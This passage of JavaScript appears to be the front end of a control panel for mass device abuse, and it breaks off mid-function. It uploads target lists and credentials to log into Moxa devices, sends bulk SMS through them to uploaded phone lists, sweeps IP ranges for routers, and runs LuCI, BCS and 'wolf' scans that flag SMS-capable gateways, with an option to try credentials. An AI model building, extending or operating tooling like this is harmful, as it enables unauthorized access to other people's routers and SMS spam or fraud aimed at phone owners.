  var rc = document.getElementById('moxaResultsContainer');
  var timer = null, current = null;
  form.addEventListener('submit', async function(e){
    e.preventDefault();
    btn.disabled = true; st.style.display='block'; st.textContent='Uploading...';
    var fd = new FormData();
    fd.append('file', document.getElementById('moxa_file').files[0]);
    fd.append('user', document.getElementById('moxa_user').value);
    fd.append('password', document.getElementById('moxa_pass').value);
    try{
      var r = await fetch('/start-moxa', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('moxaJob', d.job_id);
      st.textContent = 'Started (' + d.total + ')';
      rc.style.display = 'block';
      if(timer) clearInterval(timer);
      timer = setInterval(pollMoxa, 2000); pollMoxa();
    }catch(err){ st.textContent = 'Error: ' + err.message; btn.disabled = false; }
  });
  async function pollMoxa(){
    if(!current) return;
    try{
      var r = await fetch('/status-moxa/' + current);
      var d = await r.json();
      if(d.detail){ clearInterval(timer); return; }
      var pct = d.total ? Math.round(d.done/d.total*100) : 0;
      document.getElementById('moxaProgressBar').style.width = pct + '%';
      document.getElementById('moxaProgressText').textContent = d.done + '/' + d.total + ' (' + pct + '%) - ' + d.status;
      var sc = 0, html = '';
      (d.results || []).slice().reverse().forEach(function(x, i){
        if(x.status === 'success') sc++;
        var b = x.status === 'success' ? '<span class="badge badge-success">OK</span>' : '<span class="badge badge-fail">FAIL</span>';
        html += '<tr><td>' + (d.results.length-i) + '</td><td dir="ltr">' + x.target + '</td><td>' + b + '</td><td dir="ltr" style="font-size:11px">' + (x.reason||'') + '</td></tr>';
      });
      document.querySelector('#moxaResultsTable tbody').innerHTML = html;
      document.getElementById('moxaSuccessBadge').textContent = '✅ Success: ' + sc;
      document.getElementById('moxaFailBadge').textContent = '❌ Fail: ' + ((d.done||0)-sc);
      document.getElementById('moxaTotalBadge').textContent = '📊 Total: ' + (d.total||0);
      if(sc > 0){ var dl = document.getElementById('moxaDownloadLink'); dl.style.display='inline-block'; dl.href='/download-moxa-txt/'+current; }
      if(['completed','error','stopped'].indexOf(d.status)!==-1){ clearInterval(timer); btn.disabled=false; }
    }catch(e){}
  }
  (async function(){
    try{
      var jobsR = await fetch('/moxa-jobs'); var jobsD = await jobsR.json();
      var jobs = jobsD.jobs || [];
      var saved = localStorage.getItem('moxaJob');
      var active = jobs.find(function(j){ return j.status === 'running'; });
      if(active){ saved = active.job_id; }
      else if(!saved || !jobs.some(function(j){ return j.job_id === saved; })){
        saved = jobs.length > 0 ? jobs[0].job_id : null;
      }
      if(saved){
        current = saved; localStorage.setItem('moxaJob', saved);
        rc.style.display='block'; pollMoxa(); timer = setInterval(pollMoxa, 2000);
      }
    }catch(e){ console.error('Moxa resume:', e); }
  })();
}catch(e){ console.error('MoxaLogin:', e); }
})();

(function(){
try{
  var form = document.getElementById('moxaSmsForm'); if(!form) return;
  var btn = document.getElementById('moxaSmsBtn');
  var stopBtn = document.getElementById('moxaSmsStopBtn');
  var st = document.getElementById('moxaSmsStatus');
  var rc = document.getElementById('moxaSmsResultsContainer');
  var timer = null, current = null;
  stopBtn.addEventListener('click', async function(){
    if(!current) return;
    if(!confirm('Stop?')) return;
    try{ await fetch('/stop-moxa-sms/'+current, {method:'POST'}); st.textContent='Stopping...'; }catch(e){}
  });
  form.addEventListener('submit', async function(e){
    e.preventDefault();
    btn.disabled = true; st.style.display='block'; st.textContent='Uploading...';
    var fd = new FormData();
    fd.append('targets', document.getElementById('sms_targets').files[0]);
    fd.append('phones', document.getElementById('sms_phones').files[0]);
    if(document.getElementById('sms_msg_file').files.length) fd.append('msg_file', document.getElementById('sms_msg_file').files[0]);
    fd.append('msg_text', document.getElementById('sms_msg_text').value);
    fd.append('user', document.getElementById('sms_user').value);
    fd.append('password', document.getElementById('sms_pass').value);
    fd.append('delay', document.getElementById('sms_delay').value);
    try{
      var r = await fetch('/start-moxa-sms', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('smsJob', d.job_id);
      st.textContent = 'Started (' + d.total + ')';
      rc.style.display = 'block'; stopBtn.style.display = 'block';
      if(timer) clearInterval(timer);
      timer = setInterval(pollSms, 2000); pollSms();
    }catch(err){ st.textContent = 'Error: ' + err.message; btn.disabled = false; }
  });
  async function pollSms(){
    if(!current) return;
    try{
      var r = await fetch('/status-moxa-sms/' + current);
      var d = await r.json();
      if(d.detail){ clearInterval(timer); return; }
      var pct = d.total ? Math.round(d.done/d.total*100) : 0;
      document.getElementById('moxaSmsProgressBar').style.width = pct + '%';
      document.getElementById('moxaSmsProgressText').textContent = d.done + '/' + d.total + ' (' + pct + '%) - ' + d.status;
      stopBtn.style.display = (d.status === 'running') ? 'block' : 'none';
      var html = '';
      (d.results || []).slice().reverse().forEach(function(x, i){
        var b = x.status === 'success' ? '<span class="badge badge-success">OK</span>' : '<span class="badge badge-fail">FAIL</span>';
        html += '<tr><td>' + (d.results.length-i) + '</td><td dir="ltr">' + x.target + '</td><td dir="ltr">' + x.phone + '</td><td>' + b + '</td><td dir="ltr" style="font-size:11px">' + (x.reason||'') + '</td></tr>';
      });
      document.querySelector('#moxaSmsResultsTable tbody').innerHTML = html;
      if(['completed','error','stopped'].indexOf(d.status)!==-1){ clearInterval(timer); btn.disabled=false; stopBtn.style.display='none'; }
    }catch(e){}
  }
  (async function(){
    try{
      var jobsR = await fetch('/moxa-sms-jobs'); var jobsD = await jobsR.json();
      var jobs = jobsD.jobs || [];
      var saved = localStorage.getItem('smsJob');
      var active = jobs.find(function(j){ return j.status === 'running'; });
      if(active){ saved = active.job_id; }
      else if(!saved || !jobs.some(function(j){ return j.job_id === saved; })){
        saved = jobs.length > 0 ? jobs[0].job_id : null;
      }
      if(saved){
        current = saved; localStorage.setItem('smsJob', saved);
        rc.style.display='block'; pollSms(); timer = setInterval(pollSms, 2000);
      }
    }catch(e){ console.error('SMS resume:', e); }
  })();
}catch(e){ console.error('MoxaSMS:', e); }
})();

(function(){
try{
  var form = document.getElementById('rangeForm'); if(!form) return;
  var btn = document.getElementById('rangeBtn');
  var st = document.getElementById('rangeStatus');
  var rc = document.getElementById('rangeResultsContainer');
  var timer = null, current = null;
  form.addEventListener('submit', async function(e){
    e.preventDefault();
    btn.disabled = true; st.style.display='block'; st.textContent='Starting...';
    var fd = new FormData();
    fd.append('start_ip', document.getElementById('range_start').value);
    fd.append('end_ip', document.getElementById('range_end').value || '');
    fd.append('port', document.getElementById('range_port').value);
    fd.append('batch_size', document.getElementById('range_batch').value);
    fd.append('concurrency', document.getElementById('range_conc').value);
    try{
      var r = await fetch('/start-range', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('rangeJob', d.job_id);
      st.textContent = 'Started';
      rc.style.display = 'block';
      if(timer) clearInterval(timer);
      timer = setInterval(pollRange, 2000); pollRange();
    }catch(err){ st.textContent = 'Error: ' + err.message; btn.disabled = false; }
  });
  document.getElementById('rangeContinueBtn').addEventListener('click', async function(){
    if(!current) return; this.disabled = true;
    try{
      await fetch('/continue-range/'+current, {method:'POST'});
      if(timer) clearInterval(timer);
      timer = setInterval(pollRange, 2000); pollRange();
    }catch(err){ alert('Error'); this.disabled = false; }
  });
  async function pollRange(){
    if(!current) return;
    try{
      var r = await fetch('/status-range/' + current);
      var d = await r.json();
      if(d.detail){ clearInterval(timer); return; }
      var results = d.results || [];
      var ok = 0, fail = 0;
      results.forEach(function(x){ if(x.status==='ok') ok++; else fail++; });
      document.getElementById('rangeProgressText').textContent = 'Status: ' + d.status + ' | Done: ' + d.processed;
      document.getElementById('rangeOkBadge').textContent = '✅ OK: ' + ok;
      document.getElementById('rangeFailBadge').textContent = '❌ Fail: ' + fail;
      document.getElementById('rangeTotalBadge').textContent = '📊 Total: ' + results.length;
      var html = '';
      results.slice(-200).reverse().forEach(function(x, i){
        var b = x.status === 'ok' ? '<span class="badge badge-success">OK</span>' : '<span class="badge badge-fail">FAIL</span>';
        var shot = x.has_screenshot ? '<a href="/range-screenshot/'+current+'/'+x.ip+'/'+x.port+'" target="_blank" style="color:#38bdf8">📸</a>' : '-';
        html += '<tr><td>'+(results.length-i)+'</td><td dir="ltr">'+x.ip+'</td><td>'+x.port+'</td><td dir="ltr" style="font-size:11px">'+(x.server||'-')+'</td><td dir="ltr" style="font-size:11px">'+((x.title||'').substring(0,50))+'</td><td>'+b+'</td><td>'+shot+'</td></tr>';
      });
      document.querySelector('#rangeResultsTable tbody').innerHTML = html;
      if(results.length > 0){ var dl = document.getElementById('rangeDownloadLink'); dl.style.display='inline-block'; dl.href='/download-range/'+current; }
      var cb = document.getElementById('rangeContinueBtn');
      cb.style.display = (d.status === 'paused') ? 'inline-block' : 'none';
      if(d.status === 'paused') cb.disabled = false;
      if(d.status === 'completed' || d.status === 'error'){ clearInterval(timer); btn.disabled=false; }
    }catch(e){}
  }
  (async function(){
    try{
      var jobsR = await fetch('/range-jobs'); var jobsD = await jobsR.json();
      var jobs = jobsD.jobs || [];
      var saved = localStorage.getItem('rangeJob');
      var active = jobs.find(function(j){ return j.status === 'running' || j.status === 'processing' || j.status === 'pending' || j.status === 'paused'; });
      if(active){ saved = active.job_id; }
      else if(!saved || !jobs.some(function(j){ return j.job_id === saved; })){
        saved = jobs.length > 0 ? jobs[0].job_id : null;
      }
      if(saved){
        current = saved; localStorage.setItem('rangeJob', saved);
        rc.style.display='block'; pollRange(); timer = setInterval(pollRange, 2000);
      }
    }catch(e){ console.error('Range resume:', e); }
  })();
}catch(e){ console.error('Range:', e); }
})();

(function(){
try{
  var form = document.getElementById('scanAllForm'); if(!form) return;
  var btn = document.getElementById('scanAllBtn');
  var stopBtn = document.getElementById('scanAllStopBtn');
  var st = document.getElementById('scanAllStatus');
  var rc = document.getElementById('scanAllResults');
  var timer = null, current = null;
  function esc(s){
    if(!s) return '';
    return String(s).replace(/[&<>"']/g, function(c){
      return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c];
    });
  }
  stopBtn.addEventListener('click', async function(){
    if(!current) return;
    if(!confirm('Stop?')) return;
    try{ await fetch('/stop-scan-all/'+current, {method:'POST'}); st.textContent='Stopping...'; }catch(e){}
  });
  form.addEventListener('submit', async function(e){
    e.preventDefault();
    btn.disabled = true; btn.textContent = '⏳ Uploading...';
    st.style.display = 'block'; st.textContent = 'Uploading...';
    var fd = new FormData();
    fd.append('file', document.getElementById('scanAllFile').files[0]);
    fd.append('timeout', document.getElementById('scanAllTimeout').value);
    fd.append('concurrency', document.getElementById('scanAllConc').value);
    try{
      var r = await fetch('/scan-all-urls', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('scanAllJob', d.job_id);
      st.textContent = 'Scanning ' + d.total + ' URLs...';
      rc.style.display = 'block'; stopBtn.style.display = 'block';
      btn.textContent = '⏳ Scanning...';
      document.getElementById('scanAllSuccessBanner').style.display = 'none';
      document.getElementById('scanAllRouterList').textContent = '(none yet)';
      if(timer) clearInterval(timer);
      timer = setInterval(poll, 2000); poll();
    }catch(err){ st.textContent = 'Error: ' + err.message; btn.disabled = false; btn.textContent = '🚀 Scan All'; }
  });
  async function poll(){
    if(!current) return;
    try{
      var r = await fetch('/status-scan-all/' + current);
      var d = await r.json();
      if(d.detail){ clearInterval(timer); return; }
      var pct = d.total ? Math.round(d.done/d.total*100) : 0;
      document.getElementById('scanAllProgressBar').style.width = pct + '%';
      document.getElementById('scanAllProgressText').textContent = d.done + '/' + d.total + ' (' + pct + '%) - ' + d.status;
      var routers = d.routers || [];
      var results = d.results || [];
      document.getElementById('scanAllRouterBadge').textContent = '🎯 Routers: ' + routers.length;
      var failCount = 0;
      results.forEach(function(x){ if(x.status !== 'ok') failCount++; });
      document.getElementById('scanAllFailBadge').textContent = '❌ Failed: ' + failCount;
      document.getElementById('scanAllDoneBadge').textContent = '✅ Done: ' + d.done;
      if(routers.length > 0) document.getElementById('scanAllRouterList').textContent = routers.join('\n');
      var html = '';
      results.slice().reverse().forEach(function(x, i){
        var badge = x.is_router 
          ? '<span class="badge badge-success">✅ ROUTER</span>'
          : (x.status === 'ok' ? '<span class="badge badge-normal">⚪ NORMAL</span>' : '<span class="badge badge-fail">❌ FAIL</span>');
        var title = esc(x.title || '-');
        if(title.length > 40) title = title.substring(0,40) + '...';
        html += '<tr><td>'+(x.index+1)+'</td><td dir="ltr" style="max-width:180px;overflow:hidden;text-overflow:ellipsis">'+esc(x.url)+'</td><td dir="ltr" style="max-width:150px;overflow:hidden;text-overflow:ellipsis;font-size:11px">'+title+'</td><td>'+badge+'</td><td>'+(x.score||0)+'</td></tr>';
      });
      document.getElementById('scanAllTableBody').innerHTML = html;
      stopBtn.style.display = (d.status === 'running') ? 'block' : 'none';
      if(d.status === 'completed' || d.status === 'stopped' || d.status === 'error'){
        clearInterval(timer); btn.disabled = false; btn.textContent = '🚀 Scan All'; stopBtn.style.display = 'none';
        if(routers.length > 0){
          document.getElementById('scanAllSuccessBanner').style.display = 'block';
          document.getElementById('scanAllSuccessText').textContent = '🎯 ' + routers.length + ' router(s) found out of ' + d.total + ' URLs';
          document.getElementById('scanAllDownloadBtn').href = '/download-routers/' + current;
        } else {
          st.textContent = 'Done - 0 routers found';
        }
      }
    }catch(e){}
  }
  (async function(){
    try{
      var jobsR = await fetch('/scan-all-jobs'); var jobsD = await jobsR.json();
      var jobs = jobsD.jobs || [];
      var saved = localStorage.getItem('scanAllJob');
      var active = jobs.find(function(j){ return j.status === 'running'; });
      if(active){ saved = active.job_id; }
      else if(!saved || !jobs.some(function(j){ return j.job_id === saved; })){
        saved = jobs.length > 0 ? jobs[0].job_id : null;
      }
      if(saved){
        current = saved; localStorage.setItem('scanAllJob', saved);
        rc.style.display='block'; poll(); timer = setInterval(poll, 2000);
      }
    }catch(e){ console.error('Scanner resume:', e); }
  })();
}catch(e){ console.error('AutoScanner:', e); }
})();

(function(){
try{
  var form = document.getElementById('urlShotForm'); if(!form) return;
  var uploadBtn = document.getElementById('urlShotBtn');
  var nextBtn = document.getElementById('urlShotNextBtn');
  var statusEl = document.getElementById('urlShotStatus');
  var resultsEl = document.getElementById('urlShotResults');
  var listEl = document.getElementById('urlShotList');
  var progressText = document.getElementById('urlShotProgress');
  var progressBar = document.getElementById('urlShotProgressBar');
  var downloadLink = document.getElementById('urlShotDownloadLink');
  var current = null;
  function esc(s){ if(!s) return ''; return String(s).replace(/[&<>"']/g, function(c){ return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]; }); }
  function upd(d,t){ progressText.textContent = d+' / '+t+' processed'; var p = t ? Math.round(d/t*100) : 0; progressBar.style.width = p+'%'; }
  function show(x){
    var bc = x.status!=='ok' ? '#ef4444' : '#10b981';
    var b = x.status!=='ok' ? '<span class="badge badge-fail">❌ FAIL</span>' : '<span class="badge badge-success">✅ OK</span>';
    var h = '<div style="background:rgba(0,0,0,.3);padding:15px;border-radius:10px;margin-bottom:12px;border-right:4px solid '+bc+'">';
    h += '<div style="font-weight:700;color:#38bdf8;margin-bottom:8px;word-break:break-all">#'+(x.index+1)+' — '+esc(x.url)+'</div>';
    h += '<div style="display:flex;flex-wrap:wrap;gap:12px;font-size:12px;color:#9ca3af;margin-bottom:8px">';
    if(x.server) h += '<span>Server: <b style="color:#34d399">'+esc(x.server)+'</b></span>';
    if(x.http_status) h += '<span>HTTP: <b>'+x.http_status+'</b></span>';
    h += '<span>'+b+'</span></div>';
    if(x.title) h += '<div style="font-size:12px;color:#9ca3af;margin-bottom:8px">Title: '+esc(x.title)+'</div>';
    if(x.reason) h += '<div style="font-size:11px;color:#f87171;margin-bottom:8px">'+esc(x.reason)+'</div>';
    if(x.has_screenshot) h += '<img src="/url-shot-img/'+current+'/'+x.index+'?t='+Date.now()+'" style="max-width:100%;border-radius:8px;display:block">';
    h += '</div>';
    listEl.insertAdjacentHTML('afterbegin', h);
  }
  form.addEventListener('submit', async function(e){
    e.preventDefault();
    uploadBtn.disabled = true; uploadBtn.textContent = '⏳ Uploading...';
    statusEl.style.display = 'block'; statusEl.textContent = 'Uploading...';
    var fd = new FormData();
    fd.append('file', document.getElementById('urlShotFile').files[0]);
    fd.append('timeout', document.getElementById('urlShotTimeout').value);
    try{
      var r = await fetch('/start-url-shot', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('urlShotJob', d.job_id);
      statusEl.textContent = 'Ready — '+d.total+' URLs. Click Next.';
      resultsEl.style.display = 'block'; nextBtn.style.display = 'block';
      nextBtn.disabled = false; nextBtn.textContent = '➡️ Next URL';
      listEl.innerHTML = ''; downloadLink.style.display = 'none';
      upd(0, d.total);
    }catch(err){ statusEl.textContent = '❌ '+err.message; }
    uploadBtn.disabled = false; uploadBtn.textContent = '📤 Upload';
  });
  nextBtn.addEventListener('click', async function(){
    if(!current) return;
    nextBtn.disabled = true; nextBtn.textContent = '⏳ Processing...';
    var cnt = parseInt(document.getElementById('urlShotCount').value || '1');
    try{
      listEl.innerHTML = '';
      var r = await fetch('/next-url-shot/'+current+'?count='+cnt, {method:'POST'});
      var d = await r.json();
      if(d.results && d.results.length){ d.results.forEach(show); }
      upd(d.processed, d.total);
      if(d.processed > 0){ downloadLink.style.display = 'inline-block'; downloadLink.href = '/download-url-shot/'+current; }
      if(d.done){ nextBtn.textContent = '✅ All Done'; nextBtn.disabled = true; }
      else { nextBtn.textContent = '➡️ Next URL'; nextBtn.disabled = false; }
    }catch(err){ nextBtn.textContent = '❌ Error — Retry'; nextBtn.disabled = false; }
  });
  (async function(){
    try{
      var jr = await fetch('/url-shot-jobs'); var jd = await jr.json();
      var jobs = jd.jobs || [];
      var saved = localStorage.getItem('urlShotJob');
      var active = jobs.find(function(j){ return j.status === 'processing'; });
      if(active) saved = active.job_id;
      else if(!saved || !jobs.some(function(j){ return j.job_id === saved; })) saved = jobs.length ? jobs[0].job_id : null;
      if(saved){
        current = saved; localStorage.setItem('urlShotJob', saved);
        resultsEl.style.display = 'block';
        var sr = await fetch('/status-url-shot/'+saved); var sd = await sr.json();
        if(!sd.detail){
          upd(sd.processed, sd.total);
          if(sd.results && sd.results.length) show(sd.results[sd.results.length-1]);
          if(sd.processed > 0){ downloadLink.style.display = 'inline-block'; downloadLink.href = '/download-url-shot/'+current; }
          nextBtn.style.display = 'block';
          if(sd.processed >= sd.total){ nextBtn.textContent = '✅ All Done'; nextBtn.disabled = true; }
          else { nextBtn.disabled = false; nextBtn.textContent = '➡️ Next URL'; }
        }
      }
    }catch(e){}
  })();
}catch(e){ console.error('URLShot:', e); }
})();

(function(){
try{
  var form = document.getElementById('luciScanForm'); if(!form) return;
  var btn = document.getElementById('luciScanBtn');
  var stopBtn = document.getElementById('luciScanStopBtn');
  var st = document.getElementById('luciScanStatus');
  var rc = document.getElementById('luciScanResults');
  var timer = null, current = null;
  function esc(s){ if(!s) return ''; return String(s).replace(/[&<>"']/g, function(c){ return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]; }); }
  stopBtn.addEventListener('click', async function(){
    if(!current) return;
    if(!confirm('Stop scanning?')) return;
    try{ await fetch('/stop-luci-scan/'+current, {method:'POST'}); st.textContent='Stopping...'; }catch(e){}
  });
  form.addEventListener('submit', async function(e){
    e.preventDefault();
    btn.disabled = true; btn.textContent = '⏳ Uploading...';
    st.style.display = 'block'; st.textContent = 'Uploading...';
    var fd = new FormData();
    fd.append('file', document.getElementById('luciScanFile').files[0]);
    var pf = document.getElementById('luciPortsFile');
    if(pf && pf.files && pf.files.length) fd.append('ports_file', pf.files[0]);
    fd.append('timeout', document.getElementById('luciScanTimeout').value);
    fd.append('threads', document.getElementById('luciScanThreads').value);
    try{
      var r = await fetch('/start-luci-scan', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('luciScanJob', d.job_id);
      st.textContent = 'Scanning ' + d.total + ' targets...';
      rc.style.display = 'block'; stopBtn.style.display = 'block';
      btn.textContent = '⏳ Scanning...';
      if(timer) clearInterval(timer);
      timer = setInterval(poll, 2000); poll();
    }catch(err){ st.textContent = 'Error: ' + err.message; btn.disabled = false; btn.textContent = '🚀 Start Scan'; }
  });
  async function poll(){
    if(!current) return;
    try{
      var r = await fetch('/status-luci-scan/' + current);
      var d = await r.json();
      if(d.detail){ clearInterval(timer); return; }
      var pct = d.total ? Math.round(d.done/d.total*100) : 0;
      document.getElementById('luciScanProgressBar').style.width = pct + '%';
      var etaTxt = '';
      if(d.eta_seconds && d.rate_per_sec && d.status === 'running'){
        var em = Math.floor(d.eta_seconds / 60);
        var es = d.eta_seconds % 60;
        etaTxt = ' | ' + d.rate_per_sec + '/s | ETA: ' + em + 'm ' + es + 's';
      }
      document.getElementById('luciScanProgress').textContent = d.done + '/' + d.total + ' (' + pct + '%) - ' + d.status + etaTxt;
      document.getElementById('luciScanFoundBadge').textContent = '📡 Found: ' + (d.found_count || 0);
      document.getElementById('luciScanSmsBadge').textContent = '📱 SMS: ' + (d.sms_count || 0);
      document.getElementById('luciScanDoneBadge').textContent = '✅ Done: ' + d.done;
      var html = '';
      (d.results || []).slice().reverse().forEach(function(x, i){
        var smsB = x.has_sms ? '<span class="badge badge-success">📱 SMS</span>' : '<span class="badge badge-normal">-</span>';
        var rH = (x.reasons||[]).map(function(r){ return '<span class="badge" style="background:rgba(6,182,212,.2);color:#22d3ee;margin:2px">'+esc(r)+'</span>'; }).join('');
        html += '<tr><td>'+(i+1)+'</td><td dir="ltr">'+esc(x.ip)+':'+x.port+'</td><td dir="ltr" style="font-size:11px">'+esc(x.title||'-')+'</td><td dir="ltr">'+(rH||'-')+'</td><td>'+smsB+'</td></tr>';
      });
      document.querySelector('#luciScanTable tbody').innerHTML = html;
      stopBtn.style.display = (d.status === 'running') ? 'block' : 'none';
      if((d.found_count || 0) > 0){
        var dl = document.getElementById('luciScanDownloadLink');
        dl.style.display = 'inline-block'; dl.href = '/download-luci-scan/' + current;
      }
      if(d.status === 'completed' || d.status === 'stopped' || d.status === 'error'){
        clearInterval(timer); btn.disabled = false; btn.textContent = '🚀 Start Scan'; stopBtn.style.display = 'none';
      }
    }catch(e){ console.error(e); }
  }
  (async function(){
    try{
      var jr = await fetch('/luci-scan-jobs'); var jd = await jr.json();
      var jobs = jd.jobs || [];
      var saved = localStorage.getItem('luciScanJob');
      var active = jobs.find(function(j){ return j.status === 'running'; });
      if(active) saved = active.job_id;
      else if(!saved || !jobs.some(function(j){ return j.job_id === saved; })) saved = jobs.length ? jobs[0].job_id : null;
      if(saved){
        current = saved; localStorage.setItem('luciScanJob', saved);
        rc.style.display = 'block'; poll(); timer = setInterval(poll, 2000);
      }
    }catch(e){}
  })();
}catch(e){ console.error('LuciScan:', e); }
})();

(function(){
try{
  var form = document.getElementById('bcsScanForm'); if(!form) return;
  var btn = document.getElementById('bcsScanBtn');
  var stopBtn = document.getElementById('bcsScanStopBtn');
  var st = document.getElementById('bcsScanStatus');
  var rc = document.getElementById('bcsScanResults');
  var timer = null, current = null;
  function esc(s){ if(!s) return ''; return String(s).replace(/[&<>"']/g, function(c){ return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]; }); }
  stopBtn.addEventListener('click', async function(){
    if(!current) return;
    if(!confirm('Stop scanning?')) return;
    try{ await fetch('/stop-bcs-scan/'+current, {method:'POST'}); st.textContent='Stopping...'; }catch(e){}
  });
  form.addEventListener('submit', async function(e){
    e.preventDefault();
    btn.disabled = true; btn.textContent = '⏳ Uploading...';
    st.style.display = 'block'; st.textContent = 'Uploading...';
    var fd = new FormData();
    fd.append('file', document.getElementById('bcsScanFile').files[0]);
    var pf = document.getElementById('bcsPortsFile');
    if(pf && pf.files && pf.files.length) fd.append('ports_file', pf.files[0]);
    fd.append('timeout', document.getElementById('bcsTimeout').value);
    fd.append('threads', document.getElementById('bcsThreads').value);
    try{
      var r = await fetch('/start-bcs-scan', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('bcsScanJob', d.job_id);
      st.textContent = 'Scanning ' + d.total + ' targets...';
      rc.style.display = 'block'; stopBtn.style.display = 'block';
      btn.textContent = '⏳ Scanning...';
      if(timer) clearInterval(timer);
      timer = setInterval(poll, 2000); poll();
    }catch(err){ st.textContent = 'Error: ' + err.message; btn.disabled = false; btn.textContent = '🚀 Start Scan'; }
  });
  async function poll(){
    if(!current) return;
    try{
      var r = await fetch('/status-bcs-scan/' + current);
      var d = await r.json();
      if(d.detail){ clearInterval(timer); return; }
      var pct = d.total ? Math.round(d.done/d.total*100) : 0;
      document.getElementById('bcsScanProgressBar').style.width = pct + '%';
      var etaTxt = '';
      if(d.eta_seconds && d.rate_per_sec && d.status === 'running'){
        var em = Math.floor(d.eta_seconds / 60);
        var es = d.eta_seconds % 60;
        etaTxt = ' | ' + d.rate_per_sec + '/s | ETA: ' + em + 'm ' + es + 's';
      }
      document.getElementById('bcsScanProgress').textContent = d.done + '/' + d.total + ' (' + pct + '%) - ' + d.status + etaTxt;
      document.getElementById('bcsFoundBadge').textContent = '🔧 Found: ' + (d.found_count || 0);
      document.getElementById('bcsSmsBadge').textContent = '📱 SMS: ' + (d.sms_count || 0);
      document.getElementById('bcsDoneBadge').textContent = '✅ Done: ' + d.done;
      var html = '';
      (d.results || []).slice().reverse().forEach(function(x, i){
        var smsB = x.has_sms ? '<span class="badge badge-success">📱 SMS</span>' : '<span class="badge badge-normal">-</span>';
        html += '<tr><td>'+(i+1)+'</td><td dir="ltr">'+esc(x.ip)+':'+x.port+'</td><td dir="ltr">'+esc(x.scheme||'')+'</td><td dir="ltr">'+esc(x.model||'-')+'</td><td dir="ltr">'+esc(x.oem||'-')+'</td><td dir="ltr" style="font-size:11px">'+esc(x.rtver||'-')+'</td><td>'+smsB+'</td></tr>';
      });
      document.querySelector('#bcsScanTable tbody').innerHTML = html;
      stopBtn.style.display = (d.status === 'running') ? 'block' : 'none';
      if((d.found_count || 0) > 0){
        var dlA = document.getElementById('bcsDownloadAllLink');
        dlA.style.display = 'inline-block'; dlA.href = '/download-bcs-scan/' + current;
        var dlS = document.getElementById('bcsDownloadSmsLink');
        if((d.sms_count || 0) > 0){
          dlS.style.display = 'inline-block'; dlS.href = '/download-bcs-scan/' + current + '?sms_only=1';
        } else dlS.style.display = 'none';
      }
      if(d.status === 'completed' || d.status === 'stopped' || d.status === 'error'){
        clearInterval(timer); btn.disabled = false; btn.textContent = '🚀 Start Scan'; stopBtn.style.display = 'none';
      }
    }catch(e){ console.error(e); }
  }
  (async function(){
    try{
      var jr = await fetch('/bcs-scan-jobs'); var jd = await jr.json();
      var jobs = jd.jobs || [];
      var saved = localStorage.getItem('bcsScanJob');
      var active = jobs.find(function(j){ return j.status === 'running'; });
      if(active) saved = active.job_id;
      else if(!saved || !jobs.some(function(j){ return j.job_id === saved; })) saved = jobs.length ? jobs[0].job_id : null;
      if(saved){
        current = saved; localStorage.setItem('bcsScanJob', saved);
        rc.style.display = 'block'; poll(); timer = setInterval(poll, 2000);
      }
    }catch(e){}
  })();
}catch(e){ console.error('BcsScan:', e); }
})();

(function(){
try{
  var form = document.getElementById('wolfScanForm'); if(!form) return;
  var btn = document.getElementById('wolfScanBtn');
  var stopBtn = document.getElementById('wolfScanStopBtn');
  var st = document.getElementById('wolfScanStatus');
  var rc = document.getElementById('wolfScanResults');
  var timer = null, current = null;
  function esc(s){ if(!s) return ''; return String(s).replace(/[&<>"']/g, function(c){ return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]; }); }
  stopBtn.addEventListener('click', async function(){
    if(!current) return;
    if(!confirm('Stop scanning?')) return;
    try{ await fetch('/stop-wolf-scan/'+current, {method:'POST'}); st.textContent='Stopping...'; }catch(e){}
  });
  form.addEventListener('submit', async function(e){
    e.preventDefault();
    btn.disabled = true; btn.textContent = '⏳ Uploading...';
    st.style.display = 'block'; st.textContent = 'Uploading...';
    var fd = new FormData();
    fd.append('file', document.getElementById('wolfScanFile').files[0]);
    var pf = document.getElementById('wolfPortsFile');
    if(pf && pf.files && pf.files.length) fd.append('ports_file', pf.files[0]);
    fd.append('timeout', document.getElementById('wolfTimeout').value);
    fd.append('threads', document.getElementById('wolfThreads').value);
    if(document.getElementById('wolfProbe').checked) fd.append('probe', 'true');
    if(document.getElementById('wolfCreds').checked) fd.append('try_creds', 'true');
    try{
      var r = await fetch('/start-wolf-scan', {method:'POST', body:fd});
      var d = await r.json();
      if(!r.ok) throw new Error(d.detail || 'Error');
      current = d.job_id; localStorage.setItem('wolfScanJob', d.job_id);
      st.textContent = 'Scanning ' + d.total + ' targets...';
      rc.style.display = 'block'; stopBtn.style.display = 'block';
      btn.textContent = '⏳ Scanning...';
      document.getElementById('wolfVendorSection').style.display = 'none';
      document.getElementById('wolfVendorList').innerHTML = '';
      if(timer) clearInterval(timer);
      timer = setInterval(poll, 2000); poll();
    }catch(err){ st.textContent = 'Error: ' + err.message; btn.disabled = false; btn.textContent = '🚀 Start Scan'; }
  });
  async function updateVendors(){
    if(!current) return;
    try{
      var r = await fetch('/wolf-vendors/' + current);
      var d = await r.json();
      var vlist = d.vendors || [];
      if(vlist.length === 0) return;
      var html = '';
      vlist.forEach(function(v){
